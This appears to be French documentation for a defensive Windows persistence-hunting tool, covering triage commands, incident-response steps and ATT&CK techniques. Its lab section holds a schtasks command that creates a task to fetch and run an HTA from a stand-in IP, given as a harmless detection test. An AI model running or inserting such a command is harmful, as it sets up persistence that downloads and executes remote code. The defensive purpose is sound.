# Est-ce que quelqu'un est déjà entré, sur Windows ?

Pour `tracewarden hunt` (TW-AUD-005) sur Windows.

## Ce qui s'est passé

Les alertes disent ce qui arrive à partir de maintenant. Cette recherche trouve ce qui a été laissé avant : quelque chose qui démarre tout seul et télécharge un programme, un compte qu'aucune liste ne montre,
un antivirus à qui on a dit de regarder ailleurs. Chaque signe dit quand il est honnête, et beaucoup le sont.

**Un seul signe** est le plus souvent un outil à toi. Regarde ce qu'il nomme, sans l'ouvrir, dans un PowerShell d'administrateur :

```powershell
Get-Item 'FILE' | Format-List FullName, *Time*, Length       # quand est-il arrivé ?
Get-AuthenticodeSignature 'FILE' | Format-List Status, SignerCertificate
Get-ScheduledTask -TaskName NAME | Select-Object -ExpandProperty Actions
sc.exe qc NAME                                               # ce que lance un service
Get-CimInstance Win32_Process -Filter 'ProcessId = PID' | Format-List Name, CommandLine, CreationDate
```

**Plusieurs signes, ou un qui n'est jamais honnête** (une tâche cachée, un programme qui se fait passer pour `svchost.exe`, un écran de connexion qui ouvre une ligne de commande) : fais ceci, dans cet ordre.

1. **Coupe le réseau**, câble et Wi-Fi. Laisse la machine allumée : sinon, ce qu'elle a en mémoire est perdu.
2. **Change tes mots de passe depuis un autre appareil**, le mail d'abord, car il sert à réinitialiser les autres. Ferme les sessions ouvertes partout : les voleurs prennent les cookies des navigateurs, qui
   ouvrent un site sans mot de passe. Révoque les jetons de GitHub, de npm ou d'un cloud.
3. **Garde ce que tu as trouvé** : `tracewarden hunt --all --json > hunt.json`, sur une clé USB.
4. **Analyse-la de l'extérieur** : dans Sécurité Windows, Protection contre les virus et menaces, Options d'analyse, Antivirus Microsoft Defender (analyse hors ligne). Elle redémarre et regarde avant Windows.
5. **Réinstalle Windows**, depuis une clé USB faite sur une autre machine, et efface le disque. *Réinitialiser ce PC* se sert de ce qui est dessus : ici, ça ne suffit pas.
6. Remets tes documents, pas tes programmes.

Ce que montre la liste *STARTS BY ITSELF* n'est pas un signe. Toi seul peux dire si tu connais chaque ligne : fais-le une fois, et ce qui viendra plus tard se verra. Ce que personne n'a signé vient en premier,
avec Tracewarden, qui n'est pas encore signé.

## Comment marche l'attaque

Sur un PC, la plupart des intrus sont des voleurs de mots de passe. Ils arrivent avec un jeu piraté, une fausse mise à jour ou une commande qu'une page te demande de coller. Beaucoup prennent tout en une
minute et s'en vont. Les autres restent :

- **revenir** après un redémarrage ([TA0003](https://attack.mitre.org/tactics/TA0003/)) : une clé `Run`, une tâche, un service, ou un endroit plus rare comme WMI
  ([T1546.003](https://attack.mitre.org/techniques/T1546/003/)) ;
- **ne pas être vu** ([TA0005](https://attack.mitre.org/tactics/TA0005/)) : le nom d'une partie de Windows ([T1036.005](https://attack.mitre.org/techniques/T1036/005/)), ou un dossier que Defender a reçu l'ordre
  de ne pas regarder ([T1562.001](https://attack.mitre.org/techniques/T1562/001/)).

**En vrai :** en 2022, Microsoft a raconté comment le groupe Hafnium cachait ses tâches avec un programme appelé Tarrask : il enlevait du registre le droit de les lire, et Windows continuait à lancer ce qu'il
ne montrait plus.

## Comment se défendre

- Lance `tracewarden hunt` une fois maintenant, dans un terminal d'administrateur, puis après chaque chose bizarre. Il prend moins d'une minute.
- Sers-toi d'un compte ordinaire tous les jours. Sans les droits d'administrateur, la plupart de ces endroits sont fermés.
- Ne colle jamais une commande donnée par une page dans la fenêtre *Exécuter* ou dans PowerShell pour « prouver que tu es humain ».

**Ce que fait Tracewarden :** il lit le registre, les tâches et les fichiers qui démarrent quelque chose, et demande à Windows ce qui tourne et qui l'a signé. Il ne change rien et n'envoie rien.

**Ce qu'il ne voit pas :**

- un programme signé par quelqu'un que Windows croit : il est dans la liste, et n'est pas un signe. Certains certificats sont volés ;
- une bibliothèque posée à côté d'un programme honnête, qui la charge ([T1574](https://attack.mitre.org/techniques/T1574/)), et ce qui n'est que dans la mémoire d'un autre programme ;
- un rootkit qui ment à tous les programmes : l'analyse hors ligne voit mieux ;
- les réglages de quelqu'un dont la session est fermée, les extensions d'un navigateur, le micrologiciel.

## Essayer chez soi

Rien ici ne fait de mal. `203.0.113.7` n'appartient à personne, et la tâche est enlevée avant son heure :

```powershell
schtasks /create /tn tw-lab /tr "mshta http://203.0.113.7/a.hta" /sc once /st 23:59 /f
tracewarden hunt
schtasks /delete /tn tw-lab /f
```

Defender peut arrêter la première ligne : il connaît celle-là aussi.

## Pour aller plus loin

- [Autoruns](https://learn.microsoft.com/sysinternals/downloads/autoruns), de Microsoft : chaque endroit où quelque chose peut démarrer, plus qu'ici. Cache ce que Microsoft a signé, et lis le reste
- [Microsoft sur Tarrask](https://www.microsoft.com/security/blog/2022/04/12/tarrask-malware-uses-scheduled-tasks-for-defense-evasion/)
- `tracewarden learn windows-persistence` et `tracewarden learn windows-protection`
- `docs/adr/0042-hunting-on-windows.md` : ce qui est regardé, ce qui ne l'est pas, et pourquoi
